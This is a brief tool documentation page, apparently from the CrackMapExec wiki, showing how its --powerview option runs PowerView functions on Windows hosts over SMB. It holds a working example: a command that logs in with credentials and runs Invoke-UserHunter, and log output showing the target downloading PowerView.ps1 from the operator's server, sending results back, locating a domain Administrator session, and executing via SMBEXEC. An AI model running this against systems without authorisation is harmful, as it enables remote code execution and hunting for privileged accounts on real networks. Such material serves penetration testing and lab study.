#Using PowerView

CrackMapExec has PowerView support by using the ```--powerview``` option. With it you can specify the PowerView function you want to execute on the target(s).


Example(s):
```
#~ python crackmapexec.py 192.168.0.106 -u username -p password --powerview "Invoke-UserHunter -Threads 20"
03-12-2016 18:38:41 SMB 192.168.0.106:445 WIN7BOX    [*] Windows 6.1 Build 7601 (name:WIN7BOX) (domain:LAB)
03-12-2016 18:38:41 SMB 192.168.0.106:445 WIN7BOX    [+] Login successful LAB\username:password
03-12-2016 18:38:44 192.168.0.106 - - "GET /PowerView.ps1 HTTP/1.1" 200 -
03-12-2016 18:38:48 192.168.0.106 - - "POST / HTTP/1.1" 200 -
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            [+] Got PowerView command output
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            UserDomain   : lab.local
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            UserName     : Administrator
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            ComputerName : WIN10BOX.lab.local
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            IP           : 192.168.0.104
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            SessionFrom  : 192.168.0.103
03-12-2016 18:38:48 PARSER 192.168.0.106:57515            LocalAdmin   :
03-12-2016 18:38:48 SMB 192.168.0.106:445 WIN7BOX    [+] Executed command via SMBEXEC
```